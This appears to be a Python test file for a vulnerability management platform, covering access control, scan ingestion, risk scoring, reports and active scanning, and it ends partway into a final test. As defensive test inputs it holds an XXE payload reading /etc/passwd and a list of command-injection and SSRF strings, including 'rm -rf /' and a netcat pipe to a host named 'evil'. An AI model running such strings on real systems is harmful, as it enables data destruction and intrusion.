import secrets
from pathlib import Path
from uuid import UUID

import httpx
import pytest

from app.api.v1 import scans as scans_api
from app.db.models import (
    AuditLog,
    FindingStatus,
    ScanJobStatus,
    ScanMode,
    ScannerType,
    UserRole,
)
from app.services.threat_client import ThreatIntelligenceClient
from app.tasks.ingestion_tasks import process_scan_job
from tests.conftest import FIXTURES_DIR, create_test_user


def _build_mock_threat_client() -> ThreatIntelligenceClient:
    def handler(request: httpx.Request) -> httpx.Response:
        url = str(request.url)
        if "known_exploited_vulnerabilities" in url:
            return httpx.Response(
                200,
                json={"vulnerabilities": [{"cveID": "CVE-2024-3094"}, {"cveID": "CVE-2021-44228"}]},
            )
        if "epss" in url:
            return httpx.Response(
                200,
                json={
                    "data": [
                        {"cve": "CVE-2024-6387", "epss": "0.82"},
                        {"cve": "CVE-2023-44487", "epss": "0.35"},
                    ]
                },
            )
        if "nvd.nist.gov" in url:
            return httpx.Response(503, text="rate limited")
        return httpx.Response(404)

    return ThreatIntelligenceClient(http_client=httpx.Client(transport=httpx.MockTransport(handler)))


def _build_offline_threat_client() -> ThreatIntelligenceClient:
    def handler(_request: httpx.Request) -> httpx.Response:
        raise httpx.ConnectError("offline environment")

    return ThreatIntelligenceClient(http_client=httpx.Client(transport=httpx.MockTransport(handler)))


def test_initial_admin_registration_and_rbac_enforcement(client, db_session):
    status_resp = client.get("/api/v1/auth/setup-status")
    assert status_resp.status_code == 200
    assert status_resp.json()["needs_setup"] is True

    admin_pwd = secrets.token_urlsafe(18)
    bad_email_resp = client.post(
        "/api/v1/auth/register",
        json={"email": "not-an-email", "password": admin_pwd, "full_name": "Invalid"},
    )
    assert bad_email_resp.status_code == 422

    reg_resp = client.post(
        "/api/v1/auth/register",
        json={"email": "admin@avmrps.local", "password": admin_pwd, "full_name": "Root Admin"},
    )
    assert reg_resp.status_code == 201
    assert reg_resp.json()["role"] == UserRole.ADMIN.value

    # Subsequent public registration must be rejected
    second_reg = client.post(
        "/api/v1/auth/register",
        json={"email": "other@avmrps.local", "password": admin_pwd, "full_name": "Other"},
    )
    assert second_reg.status_code == 403

    login_resp = client.post(
        "/api/v1/auth/login",
        json={"email": "admin@avmrps.local", "password": admin_pwd},
    )
    assert login_resp.status_code == 200
    assert "access_token" in login_resp.json()

    # Auditor cannot mutate assets
    _, auditor_headers = create_test_user(db_session, "auditor@avmrps.local", UserRole.AUDITOR)
    denied = client.post(
        "/api/v1/assets",
        headers=auditor_headers,
        json={"hostname": "db-01", "ip_address": "10.0.0.5", "criticality_tier": 4},
    )
    assert denied.status_code == 403


def test_scan_upload_enrichment_tier_recalc_and_rescan_verification(
    client, db_session, monkeypatch: pytest.MonkeyPatch
):
    _, secops_headers = create_test_user(db_session, "secops@avmrps.local", UserRole.SECOPS, "SecOps Analyst")
    devops_user, devops_headers = create_test_user(
        db_session, "devops@avmrps.local", UserRole.DEVOPS_LEAD, "DevOps Lead"
    )
    _, auditor_headers = create_test_user(db_session, "audit@avmrps.local", UserRole.AUDITOR, "Auditor")

    threat_client = _build_mock_threat_client()
    monkeypatch.setattr(
        scans_api,
        "dispatch_scan_ingestion",
        lambda job_id: process_scan_job(db_session, UUID(job_id), threat_client),
    )

    # 1. Upload initial Nessus scan (hosts auto-register at Tier 3)
    nessus_bytes = (FIXTURES_DIR / "nessus_initial.nessus").read_bytes()
    upload_resp = client.post(
        "/api/v1/scans/upload",
        headers=secops_headers,
        data={"scanner_type": ScannerType.NESSUS.value},
        files={"file": ("nessus_initial.nessus", nessus_bytes, "application/xml")},
    )
    assert upload_resp.status_code == 202
    job_id = upload_resp.json()["id"]

    job_resp = client.get(f"/api/v1/scans/{job_id}", headers=secops_headers)
    assert job_resp.status_code == 200
    assert job_resp.json()["status"] == ScanJobStatus.COMPLETED.value
    assert job_resp.json()["total_findings"] == 4

    # Check KEV & EPSS enrichment + Tier 3 risk scores
    findings_resp = client.get("/api/v1/findings", headers=auditor_headers)
    assert findings_resp.status_code == 200
    items = findings_resp.json()["items"]
    assert len(items) == 4

    by_cve = {item["vulnerability"]["cve_id"]: item for item in items}
    # CVE-2024-3094: CVSS 10.0 * Tier 3 (1.5) * KEV (1.5) = 22.5 (Critical)
    assert by_cve["CVE-2024-3094"]["calculated_risk"] == 22.5
    assert by_cve["CVE-2024-3094"]["severity_label"] == "Critical"
    # CVE-2024-6387: CVSS 8.1 * Tier 3 (1.5) * EPSS 0.82 (1.5) = 18.22 (Critical)
    assert by_cve["CVE-2024-6387"]["calculated_risk"] == 18.22
    # CVE-2023-44487: CVSS 7.5 * Tier 3 (1.5) * 1.0 = 11.25 (High)
    assert by_cve["CVE-2023-44487"]["calculated_risk"] == 11.25

    # 2. Elevate payments-gw.internal to Tier 5 -> recalculates open findings
    assets_resp = client.get("/api/v1/assets", headers=secops_headers)
    payments_asset = next(a for a in assets_resp.json() if a["hostname"] == "payments-gw.internal")
    patch_asset = client.patch(
        f"/api/v1/assets/{payments_asset['id']}",
        headers=secops_headers,
        json={"criticality_tier": 5},
    )
    assert patch_asset.status_code == 200
    assert patch_asset.json()["recalculated_findings"] == 3

    recalc_findings = client.get(
        f"/api/v1/findings?asset_id={payments_asset['id']}", headers=secops_headers
    ).json()["items"]
    recalc_by_cve = {item["vulnerability"]["cve_id"]: item for item in recalc_findings}
    # CVSS 10.0 * Tier 5 (2.0) * KEV (1.5) = 30.0
    assert recalc_by_cve["CVE-2024-3094"]["calculated_risk"] == 30.0
    # CVSS 7.5 * Tier 5 (2.0) * 1.0 = 15.0 (promoted from High to Critical)
    assert recalc_by_cve["CVE-2023-44487"]["calculated_risk"] == 15.0
    assert recalc_by_cve["CVE-2023-44487"]["severity_label"] == "Critical"

    # 3. DevOps Lead can update IN_PROGRESS, cannot mark ACCEPTED_RISK
    f_44487_id = recalc_by_cve["CVE-2023-44487"]["id"]
    devops_ok = client.patch(
        f"/api/v1/findings/{f_44487_id}",
        headers=devops_headers,
        json={"status": "IN_PROGRESS", "assigned_user_id": str(devops_user.id)},
    )
    assert devops_ok.status_code == 200
    devops_forbidden = client.patch(
        f"/api/v1/findings/{f_44487_id}",
        headers=devops_headers,
        json={"status": "ACCEPTED_RISK"},
    )
    assert devops_forbidden.status_code == 403

    # SecOps accepts risk on CVE-2023-44487 -> must NOT be auto-closed by follow-up scans
    secops_accept = client.patch(
        f"/api/v1/findings/{f_44487_id}",
        headers=secops_headers,
        json={"status": "ACCEPTED_RISK", "comment": "WAF mitigating rule active"},
    )
    assert secops_accept.status_code == 200

    # 4. Also ingest Trivy JSON on IP-less asset (tests nullable INET + scanner isolation)
    trivy_bytes = (FIXTURES_DIR / "trivy_initial.json").read_bytes()
    trivy_resp = client.post(
        "/api/v1/scans/upload",
        headers=secops_headers,
        data={"scanner_type": ScannerType.TRIVY.value},
        files={"file": ("trivy_initial.json", trivy_bytes, "application/json")},
    )
    assert trivy_resp.status_code == 202

    # 5. Upload partial-fix Nessus follow-up for payments-gw.internal
    partial_bytes = (FIXTURES_DIR / "nessus_followup_partial_fix.nessus").read_bytes()
    partial_resp = client.post(
        "/api/v1/scans/upload",
        headers=secops_headers,
        data={"scanner_type": ScannerType.NESSUS.value},
        files={"file": ("nessus_followup_partial_fix.nessus", partial_bytes, "application/xml")},
    )
    assert partial_resp.status_code == 202

    after_partial = {
        item["vulnerability"]["cve_id"]: item
        for item in client.get("/api/v1/findings", headers=auditor_headers).json()["items"]
    }
    # Patched CVEs on payments-gw.internal auto-remediated
    assert after_partial["CVE-2024-3094"]["status"] == FindingStatus.REMEDIATED.value
    assert after_partial["CVE-2024-6387"]["status"] == FindingStatus.REMEDIATED.value
    # ACCEPTED_RISK preserved
    assert after_partial["CVE-2023-44487"]["status"] == FindingStatus.ACCEPTED_RISK.value
    # Unscanned auth-db.internal remains OPEN
    assert after_partial["CVE-2024-0985"]["status"] == FindingStatus.OPEN.value
    # Trivy findings remain OPEN
    assert after_partial["CVE-2024-45490"]["status"] == FindingStatus.OPEN.value

    # 6. Upload clean Nessus rescan -> closes remaining OPEN Nessus finding on auth-db.internal, keeps ACCEPTED_RISK & Trivy untouched
    clean_nessus = (FIXTURES_DIR / "nessus_followup_clean.nessus").read_bytes()
    client.post(
        "/api/v1/scans/upload",
        headers=secops_headers,
        data={"scanner_type": ScannerType.NESSUS.value},
        files={"file": ("nessus_followup_clean.nessus", clean_nessus, "application/xml")},
    )
    after_clean = {
        item["vulnerability"]["cve_id"]: item
        for item in client.get("/api/v1/findings", headers=auditor_headers).json()["items"]
    }
    assert after_clean["CVE-2024-0985"]["status"] == FindingStatus.REMEDIATED.value
    assert after_clean["CVE-2023-44487"]["status"] == FindingStatus.ACCEPTED_RISK.value
    assert after_clean["CVE-2024-45490"]["status"] == FindingStatus.OPEN.value

    # 7. Upload initial Nessus again -> regression reopens previously REMEDIATED findings!
    client.post(
        "/api/v1/scans/upload",
        headers=secops_headers,
        data={"scanner_type": ScannerType.NESSUS.value},
        files={"file": ("nessus_initial.nessus", nessus_bytes, "application/xml")},
    )
    detail = client.get(
        f"/api/v1/findings/{after_clean['CVE-2024-3094']['id']}", headers=auditor_headers
    ).json()
    assert detail["status"] == FindingStatus.OPEN.value
    actions = [log["action"] for log in detail["audit_logs"]]
    assert "REGRESSION_REOPENED" in actions
    assert "AUTO_REMEDIATED" in actions

    # 8. Analytics endpoints return coherent totals
    summary = client.get("/api/v1/analytics/summary", headers=auditor_headers).json()
    assert summary["total_assets"] == 3
    assert summary["accepted_risk_count"] == 1
    assert summary["open_findings"] >= 6

    charts = client.get("/api/v1/analytics/charts", headers=auditor_headers).json()
    assert len(charts["by_severity"]) == 4
    assert len(charts["top_risky_assets"]) > 0


def test_offline_threat_client_fallback_and_xxe_job_failure(
    client, db_session, monkeypatch: pytest.MonkeyPatch
):
    _, secops_headers = create_test_user(db_session, "secops2@avmrps.local", UserRole.SECOPS)
    offline_client = _build_offline_threat_client()
    monkeypatch.setattr(
        scans_api,
        "dispatch_scan_ingestion",
        lambda job_id: process_scan_job(db_session, UUID(job_id), offline_client),
    )

    trivy_bytes = (FIXTURES_DIR / "trivy_initial.json").read_bytes()
    resp = client.post(
        "/api/v1/scans/upload",
        headers=secops_headers,
        data={"scanner_type": ScannerType.TRIVY.value},
        files={"file": ("trivy_initial.json", trivy_bytes, "application/json")},
    )
    assert resp.status_code == 202
    assert client.get(f"/api/v1/scans/{resp.json()['id']}", headers=secops_headers).json()["status"] == "COMPLETED"

    # Malicious XXE file transitions job to FAILED safely
    xxe_bytes = b'<?xml version="1.0"?><!DOCTYPE x [<!ENTITY y SYSTEM "file:///etc/passwd">]><report/>'
    xxe_resp = client.post(
        "/api/v1/scans/upload",
        headers=secops_headers,
        data={"scanner_type": ScannerType.OPENVAS.value},
        files={"file": ("bad.xml", xxe_bytes, "application/xml")},
    )
    assert xxe_resp.status_code == 202
    failed_job = client.get(f"/api/v1/scans/{xxe_resp.json()['id']}", headers=secops_headers).json()
    assert failed_job["status"] == ScanJobStatus.FAILED.value
    assert "Unsafe XML content rejected" in failed_job["error_message"]


def test_smtp_starttls_delivery_and_graceful_fallback(monkeypatch: pytest.MonkeyPatch):
    from app.core.config import get_settings
    from app.tasks.notification_tasks import build_remediation_email_bodies, send_email_smtp

    calls: list[tuple] = []

    class FakeSMTP:
        def __init__(self, host: str, port: int, timeout: int = 15):
            calls.append(("init", host, port))

        def __enter__(self):
            return self

        def __exit__(self, exc_type, exc, tb):
            return False

        def ehlo(self):
            calls.append(("ehlo",))

        def starttls(self, context=None):
            calls.append(("starttls", context is not None))

        def login(self, user: str, password: str):
            calls.append(("login", user, bool(password)))

        def send_message(self, msg):
            calls.append(("send_message", msg["To"], msg["Subject"]))

    monkeypatch.setenv("SMTP_HOST", "smtp.example.test")
    monkeypatch.setenv("SMTP_PORT", "587")
    monkeypatch.setenv("SMTP_TLS", "true")
    monkeypatch.setenv("SMTP_USER", "sender@example.test")
    monkeypatch.setenv("SMTP_PASSWORD", secrets.token_urlsafe(16))
    monkeypatch.setenv("SMTP_FROM", "avmrps@example.test")
    get_settings.cache_clear()

    import smtplib

    monkeypatch.setattr(smtplib, "SMTP", FakeSMTP)
    subject, text_body, html_body = build_remediation_email_bodies(
        event_type="CRITICAL_DETECTED",
        cve_id="CVE-2024-3094",
        hostname="lab-prod-web",
        calculated_risk=30.0,
        severity_label="Critical",
        sla_due_date="2026-12-28T12:00:00+00:00",
        title="XZ Backdoor",
    )
    assert "CVE-2024-3094" in text_body and "lab-prod-web" in html_body
    assert "Step-by-Step Remediation Instructions" in text_body

    ok = send_email_smtp("owner@example.test", subject, text_body, html_body)
    assert ok is True
    assert ("starttls", True) in calls
    assert ("login", "sender@example.test", True) in calls

    def broken_smtp(*_args, **_kwargs):
        raise OSError("SMTP unreachable")

    monkeypatch.setattr(smtplib, "SMTP", broken_smtp)
    assert send_email_smtp("owner@example.test", subject, text_body, html_body) is False
    get_settings.cache_clear()


def test_target_hostname_override_and_critical_email_dispatch(
    client, db_session, disable_celery_email_dispatch, monkeypatch: pytest.MonkeyPatch
):
    _, secops_headers = create_test_user(db_session, "secops3@avmrps.local", UserRole.SECOPS)
    client.post(
        "/api/v1/assets",
        headers=secops_headers,
        json={
            "hostname": "lab-prod-web",
            "criticality_tier": 5,
            "owner_email": "owner@avmrps.local",
        },
    )

    offline_client = _build_offline_threat_client()
    monkeypatch.setattr(
        scans_api,
        "dispatch_scan_ingestion",
        lambda job_id: process_scan_job(db_session, UUID(job_id), offline_client),
    )

    trivy_bytes = (FIXTURES_DIR / "trivy_initial.json").read_bytes()
    resp = client.post(
        "/api/v1/scans/upload",
        headers=secops_headers,
        data={"scanner_type": ScannerType.TRIVY.value, "target_hostname": "lab-prod-web"},
        files={"file": ("trivy_initial.json", trivy_bytes, "application/json")},
    )
    assert resp.status_code == 202
    assert any(
        d["recipient"] == "owner@avmrps.local" and d["hostname"] == "lab-prod-web"
        for d in disable_celery_email_dispatch
    )

    clean_bytes = (FIXTURES_DIR / "trivy_followup_clean.json").read_bytes()
    client.post(
        "/api/v1/scans/upload",
        headers=secops_headers,
        data={"scanner_type": ScannerType.TRIVY.value, "target_hostname": "lab-prod-web"},
        files={"file": ("trivy_followup_clean.json", clean_bytes, "application/json")},
    )
    findings = client.get("/api/v1/findings?search=lab-prod-web", headers=secops_headers).json()["items"]
    assert len(findings) == 3
    assert all(f["status"] == FindingStatus.REMEDIATED.value for f in findings)


@pytest.mark.parametrize(
    "bad_scanner,bad_target",
    [
        ("TRIVY", "nginx:alpine; rm -rf /"),
        ("TRIVY", "nginx:alpine && cat /etc/passwd"),
        ("TRIVY", "$(whoami)"),
        ("TRIVY", "--help"),
        ("NMAP_VULNERS", "192.168.1.10; id"),
        ("NMAP_VULNERS", "127.0.0.1 | nc evil 4444"),
        ("NMAP_VULNERS", "-oX /tmp/evil 127.0.0.1"),
        ("NMAP_VULNERS", "8.8.8.8"),
        ("NMAP_VULNERS", "example.com"),
        ("NUCLEI", "http://127.0.0.1:8080; id"),
        ("NUCLEI", "https://example.com"),
        ("NUCLEI", "ftp://127.0.0.1/file"),
        ("NUCLEI", "http://user:pass@127.0.0.1:8080"),
        ("NUCLEI", "http://169.254.169.254/latest/meta-data/"),
        ("STRIX", "http://127.0.0.1:8080 && whoami"),
        ("STRIX", "https://public.example.org"),
        ("NESSUS", "192.168.1.10"),
    ],
)
def test_active_scan_rejects_injection_and_unauthorized_targets(
    client, db_session, bad_scanner: str, bad_target: str
):
    _, secops_headers = create_test_user(db_session, "secops-val@avmrps.local", UserRole.SECOPS)
    resp = client.post(
        "/api/v1/scans/run",
        headers=secops_headers,
        json={"scanner_type": bad_scanner, "target": bad_target},
    )
    assert resp.status_code == 422


def test_active_scan_rbac_blocks_devops_and_auditor(client, db_session):
    _, devops_headers = create_test_user(
        db_session, "devops-active@avmrps.local", UserRole.DEVOPS_LEAD
    )
    _, auditor_headers = create_test_user(
        db_session, "auditor-active@avmrps.local", UserRole.AUDITOR
    )

    for headers in (devops_headers, auditor_headers):
        resp = client.post(
            "/api/v1/scans/run",
            headers=headers,
            json={"scanner_type": "TRIVY", "target": "nginx:1.21-alpine"},
        )
        assert resp.status_code == 403


def test_active_scan_executes_subprocess_and_ingests_findings(
    client, db_session, test_upload_dir: Path, monkeypatch: pytest.MonkeyPatch
):
    import subprocess
    from app.tasks import ingestion_tasks

    _, secops_headers = create_test_user(db_session, "secops-run@avmrps.local", UserRole.SECOPS)
    client.post(
        "/api/v1/assets",
        headers=secops_headers,
        json={"hostname": "lab-prod-web", "criticality_tier": 5},
    )

    offline_client = _build_offline_threat_client()
    recorded_cmds: list[tuple[list[str], bool, int]] = []
    trivy_sample = (FIXTURES_DIR / "trivy_initial.json").read_bytes()

    def fake_subprocess_run(
        cmd, shell=True, capture_output=False, text=False, timeout=0, check=False, **_kwargs
    ):
        recorded_cmds.append((list(cmd), shell, timeout))
        out_idx = cmd.index("-o") + 1
        Path(cmd[out_idx]).write_bytes(trivy_sample)
        return subprocess.CompletedProcess(args=cmd, returncode=0, stdout="", stderr="")

    monkeypatch.setattr(subprocess, "run", fake_subprocess_run)
    monkeypatch.setattr(
        scans_api,
        "dispatch_active_scan",
        lambda job_id, scanner_type, target, target_hostname=None: ingestion_tasks.execute_active_scan(
            db_session,
            UUID(job_id),
            scanner_type,
            target,
            target_hostname=target_hostname,
            threat_client=offline_client,
        ),
    )

    resp = client.post(
        "/api/v1/scans/run",
        headers=secops_headers,
        json={
            "scanner_type": "TRIVY",
            "target": "nginx:1.21-alpine",
            "target_hostname": "lab-prod-web",
        },
    )
    assert resp.status_code == 202
    job_id = resp.json()["id"]

    job = client.get(f"/api/v1/scans/{job_id}", headers=secops_headers).json()
    assert job["status"] == ScanJobStatus.COMPLETED.value
    assert job["total_findings"] == 3

    assert len(recorded_cmds) == 1
    cmd, shell_flag, _timeout = recorded_cmds[0]
    assert shell_flag is False
    assert cmd[:4] == ["trivy", "image", "--format", "json"]
    assert cmd[-1] == "nginx:1.21-alpine"

    findings = client.get("/api/v1/findings?search=lab-prod-web", headers=secops_headers).json()["items"]
    assert len(findings) == 3

    # Verify non-zero exit code marks job FAILED cleanly
    def failing_subprocess_run(cmd, **_kwargs):
        return subprocess.CompletedProcess(args=cmd, returncode=1, stdout="", stderr="scanner failed")

    monkeypatch.setattr(subprocess, "run", failing_subprocess_run)
    fail_resp = client.post(
        "/api/v1/scans/run",
        headers=secops_headers,
        json={"scanner_type": "NMAP_VULNERS", "target": "192.168.1.10"},
    )
    assert fail_resp.status_code == 202
    fail_job = client.get(f"/api/v1/scans/{fail_resp.json()['id']}", headers=secops_headers).json()
    assert fail_job["status"] == ScanJobStatus.FAILED.value
    assert "scanner failed" in fail_job["error_message"]


def test_report_export_pdf_csv_and_scan_job_filtering(
    client, db_session, monkeypatch: pytest.MonkeyPatch
):
    _, secops_headers = create_test_user(db_session, "secops-rep@avmrps.local", UserRole.SECOPS)
    _, auditor_headers = create_test_user(
        db_session, "auditor-rep@avmrps.local", UserRole.AUDITOR, "Audit Viewer"
    )
    offline_client = _build_offline_threat_client()
    monkeypatch.setattr(
        scans_api,
        "dispatch_scan_ingestion",
        lambda job_id: process_scan_job(db_session, UUID(job_id), offline_client),
    )

    nessus_bytes = (FIXTURES_DIR / "nessus_initial.nessus").read_bytes()
    nessus_job_id = client.post(
        "/api/v1/scans/upload",
        headers=secops_headers,
        data={"scanner_type": ScannerType.NESSUS.value},
        files={"file": ("nessus_initial.nessus", nessus_bytes, "application/xml")},
    ).json()["id"]

    trivy_bytes = (FIXTURES_DIR / "trivy_initial.json").read_bytes()
    trivy_job_id = client.post(
        "/api/v1/scans/upload",
        headers=secops_headers,
        data={"scanner_type": ScannerType.TRIVY.value},
        files={"file": ("trivy_initial.json", trivy_bytes, "application/json")},
    ).json()["id"]

    # Auditor can preview and export PDF / CSV scoped to a single scan_job_id
    preview_trivy = client.get(
        "/api/v1/reports/preview",
        headers=auditor_headers,
        params={"scan_job_id": trivy_job_id},
    )
    assert preview_trivy.status_code == 200
    assert preview_trivy.json()["total_findings"] == 3

    pdf_resp = client.get(
        "/api/v1/reports/export",
        headers=auditor_headers,
        params={"format": "pdf", "scan_job_id": trivy_job_id},
    )
    assert pdf_resp.status_code == 200
    assert pdf_resp.headers["content-type"] == "application/pdf"
    assert 'attachment; filename="avmrps-report-' in pdf_resp.headers["content-disposition"]
    assert pdf_resp.content.startswith(b"%PDF-")
    assert len(pdf_resp.content) > 1000

    csv_resp = client.get(
        "/api/v1/reports/export",
        headers=auditor_headers,
        params={"format": "csv", "scan_job_id": nessus_job_id},
    )
    assert csv_resp.status_code == 200
    assert csv_resp.headers["content-type"].startswith("text/csv")
    csv_text = csv_resp.content.decode("utf-8")
    assert "CVE ID,Title,Asset Hostname" in csv_text
    assert "CVE-2024-3094" in csv_text
    # Trivy CVE must be excluded from Nessus scan_job_id report
    assert "CVE-2024-45490" not in csv_text


def test_report_recipients_and_send_rbac_with_attachment(
    client, db_session, monkeypatch: pytest.MonkeyPatch
):
    import smtplib
    from app.api import reports as reports_api
    from app.core.config import get_settings
    from app.tasks import notification_tasks

    _, secops_headers = create_test_user(
        db_session, "secops-send@avmrps.local", UserRole.SECOPS, "SecOps Sender"
    )
    _, devops_headers = create_test_user(
        db_session, "devops-send@avmrps.local", UserRole.DEVOPS_LEAD, "DevOps Engineer"
    )
    _, auditor_headers = create_test_user(
        db_session, "auditor-send@avmrps.local", UserRole.AUDITOR, "Audit Viewer"
    )

    asset_resp = client.post(
        "/api/v1/assets",
        headers=secops_headers,
        json={
            "hostname": "billing-api.internal",
            "criticality_tier": 5,
            "owner_email": "billing-owner@avmrps.local",
        },
    )
    assert asset_resp.status_code == 201
    asset_id = asset_resp.json()["id"]

    offline_client = _build_offline_threat_client()
    monkeypatch.setattr(
        scans_api,
        "dispatch_scan_ingestion",
        lambda job_id: process_scan_job(db_session, UUID(job_id), offline_client),
    )
    trivy_bytes = (FIXTURES_DIR / "trivy_initial.json").read_bytes()
    client.post(
        "/api/v1/scans/upload",
        headers=secops_headers,
        data={"scanner_type": ScannerType.TRIVY.value, "target_hostname": "billing-api.internal"},
        files={"file": ("trivy_initial.json", trivy_bytes, "application/json")},
    )

    rec_resp = client.get("/api/v1/reports/recipients", headers=auditor_headers)
    assert rec_resp.status_code == 200
    rec_emails = {r["email"] for r in rec_resp.json()}
    assert "billing-owner@avmrps.local" in rec_emails
    assert "devops-send@avmrps.local" in rec_emails

    # Unauthorized roles cannot send report emails
    for denied_headers in (devops_headers, auditor_headers):
        denied = client.post(
            "/api/v1/reports/send",
            headers=denied_headers,
            json={"recipient_email": "billing-owner@avmrps.local", "format": "pdf"},
        )
        assert denied.status_code == 403

    sent_messages = []

    class FakeSMTP:
        def __init__(self, host: str, port: int, timeout: int = 15):
            self.host = host

        def __enter__(self):
            return self

        def __exit__(self, exc_type, exc, tb):
            return False

        def ehlo(self):
            pass

        def starttls(self, context=None):
            pass

        def login(self, user: str, password: str):
            pass

        def send_message(self, msg):
            sent_messages.append(msg)

    monkeypatch.setenv("SMTP_HOST", "smtp.example.test")
    monkeypatch.setenv("SMTP_PORT", "587")
    monkeypatch.setenv("SMTP_TLS", "true")
    monkeypatch.setenv("SMTP_USER", "avmrps@example.test")
    monkeypatch.setenv("SMTP_PASSWORD", secrets.token_urlsafe(16))
    get_settings.cache_clear()
    monkeypatch.setattr(smtplib, "SMTP", FakeSMTP)
    monkeypatch.setattr(
        reports_api,
        "dispatch_report_email",
        lambda **kwargs: notification_tasks.execute_send_report_email(db_session, **kwargs),
    )

    send_resp = client.post(
        "/api/v1/reports/send",
        headers=secops_headers,
        json={
            "recipient_email": "billing-owner@avmrps.local",
            "recipient_name": "Billing Team",
            "asset_id": asset_id,
            "severity": "ALL",
            "status": "ALL",
            "format": "pdf",
            "custom_message": "Patch libexpat immediately.",
        },
    )
    assert send_resp.status_code == 202
    assert len(sent_messages) == 1
    attachments = list(sent_messages[0].iter_attachments())
    assert len(attachments) == 1
    assert attachments[0].get_filename().endswith(".pdf")
    assert attachments[0].get_payload(decode=True).startswith(b"%PDF-")

    hist_resp = client.get("/api/v1/reports/history", headers=auditor_headers)
    assert hist_resp.status_code == 200
    assert len(hist_resp.json()) == 1
    assert hist_resp.json()[0]["recipient_email"] == "billing-owner@avmrps.local"
    assert hist_resp.json()[0]["delivered"] is True
    get_settings.cache_clear()


def test_active_scan_authorization_guard_for_strix_and_active_mode(
    client, db_session, monkeypatch: pytest.MonkeyPatch
):
    from sqlalchemy import select
    from app.core.config import get_settings
    from app.tasks import ingestion_tasks

    _, secops_headers = create_test_user(db_session, "secops-strix@avmrps.local", UserRole.SECOPS)

    caps_resp = client.get("/api/v1/scans/capabilities", headers=secops_headers)
    assert caps_resp.status_code == 200
    assert "strix_enabled" in caps_resp.json()
    assert "strix_llm_configured" in caps_resp.json()

    # STRIX requires authorized=True
    unauth_strix = client.post(
        "/api/v1/scans/run",
        headers=secops_headers,
        json={
            "scanner_type": "STRIX",
            "target": "http://127.0.0.1:8080",
            "scan_mode": "ACTIVE",
            "authorized": False,
        },
    )
    assert unauth_strix.status_code == 400

    # Any scanner in ACTIVE mode requires authorized=True
    unauth_active = client.post(
        "/api/v1/scans/run",
        headers=secops_headers,
        json={
            "scanner_type": "NUCLEI",
            "target": "http://127.0.0.1:8080",
            "scan_mode": "ACTIVE",
            "authorized": False,
        },
    )
    assert unauth_active.status_code == 400

    # With authorized=True and STRIX_ENABLED=false, dispatch logs ACTIVE_SCAN_AUTHORIZED and worker fails gracefully
    monkeypatch.setenv("STRIX_ENABLED", "false")
    get_settings.cache_clear()
    monkeypatch.setattr(
        scans_api,
        "dispatch_active_scan",
        lambda job_id, scanner_type, target, target_hostname=None, scan_mode="SAFE": ingestion_tasks.execute_active_scan(
            db_session,
            UUID(job_id),
            scanner_type,
            target,
            target_hostname=target_hostname,
        ),
    )

    auth_strix = client.post(
        "/api/v1/scans/run",
        headers=secops_headers,
        json={
            "scanner_type": "STRIX",
            "target": "http://127.0.0.1:8080",
            "scan_mode": "ACTIVE",
            "authorized": True,
        },
    )
    assert auth_strix.status_code == 202
    job_id = auth_strix.json()["id"]
    job_detail = client.get(f"/api/v1/scans/{job_id}", headers=secops_headers).json()
    assert job_detail["status"] == ScanJobStatus.FAILED.value
    assert "disabled" in job_detail["error_message"].lower()
    assert "STRIX_ENABLED=true" in job_detail["error_message"]
    assert job_detail["authorized_by_user_id"] is not None

    audit_entries = db_session.scalars(
        select(AuditLog).where(AuditLog.action == "ACTIVE_SCAN_AUTHORIZED")
    ).all()
    assert len(audit_entries) == 1
    assert audit_entries[0].state_after["scanner_type"] == "STRIX"
    assert audit_entries[0].state_after["scan_mode"] == ScanMode.ACTIVE.value
    get_settings.cache_clear()


def test_nuclei_active_scan_executes_and_persists_dast_fields(
    client, db_session, test_upload_dir: Path, monkeypatch: pytest.MonkeyPatch
):
    import subprocess
    from app.tasks import ingestion_tasks

    _, secops_headers = create_test_user(db_session, "secops-nuclei@avmrps.local", UserRole.SECOPS)
    offline_client = _build_offline_threat_client()
    recorded_cmds: list[tuple[list[str], bool, object]] = []
    nuclei_jsonl = (
        '{"template-id":"CVE-2023-44487","info":{"name":"HTTP/2 Rapid Reset","severity":"critical","classification":{"cve-id":["CVE-2023-44487"],"cwe-id":["CWE-400"],"cvss-score":9.1}},"matched-at":"http://127.0.0.1:8080/api/ping","ip":"127.0.0.1","request":"GET /api/ping HTTP/1.1","curl-command":"curl -i http://127.0.0.1:8080/api/ping"}\n'
    ).encode("utf-8")

    def fake_subprocess_run(cmd, **_kwargs):
        recorded_cmds.append((list(cmd), bool(_kwargs.get("shell", True)), _kwargs.get("stdin")))
        out_idx = cmd.index("-o") + 1
        Path(cmd[out_idx]).write_bytes(nuclei_jsonl)
        return subprocess.CompletedProcess(args=cmd, returncode=0, stdout="", stderr="")

    monkeypatch.setattr(subprocess, "run", fake_subprocess_run)
    monkeypatch.setattr(
        scans_api,
        "dispatch_active_scan",
        lambda job_id, scanner_type, target, target_hostname=None, scan_mode="SAFE": ingestion_tasks.execute_active_scan(
            db_session,
            UUID(job_id),
            scanner_type,
            target,
            target_hostname=target_hostname,
            threat_client=offline_client,
        ),
    )

    resp = client.post(
        "/api/v1/scans/run",
        headers=secops_headers,
        json={
            "scanner_type": "NUCLEI",
            "target": "http://127.0.0.1:8080",
            "scan_mode": "SAFE",
            "authorized": False,
        },
    )
    assert resp.status_code == 202
    job_id = resp.json()["id"]

    job = client.get(f"/api/v1/scans/{job_id}", headers=secops_headers).json()
    assert job["status"] == ScanJobStatus.COMPLETED.value
    assert job["total_findings"] == 1

    assert len(recorded_cmds) == 1
    cmd, shell_flag, stdin_val = recorded_cmds[0]
    assert shell_flag is False
    assert stdin_val == subprocess.DEVNULL
    assert cmd[:3] == ["nuclei", "-u", "http://127.0.0.1:8080"]
    for flag in ("-ni", "-duc", "-jsonl", "-o"):
        assert flag in cmd
    assert cmd[cmd.index("-severity") + 1] == "critical,high,medium,low"
    assert cmd[cmd.index("-etags") + 1] == "dos,fuzz"
    assert cmd[cmd.index("-rl") + 1] == "100"
    assert cmd[cmd.index("-c") + 1] == "25"
    assert cmd[cmd.index("-timeout") + 1] == "5"
    assert cmd[cmd.index("-retries") + 1] == "1"

    findings = client.get(f"/api/v1/findings?scan_job_id={job_id}", headers=secops_headers).json()["items"]
    assert len(findings) == 1
    f = findings[0]
    assert f["cwe_id"] == "CWE-400"
    assert f["endpoint_url"] == "http://127.0.0.1:8080/api/ping"
    assert f["http_method"] == "GET"
    assert f["confidence"] == "HIGH"
    assert "curl -i" in f["evidence"]


def test_strix_active_scan_when_enabled_writes_and_ingests_confirmed_finding(
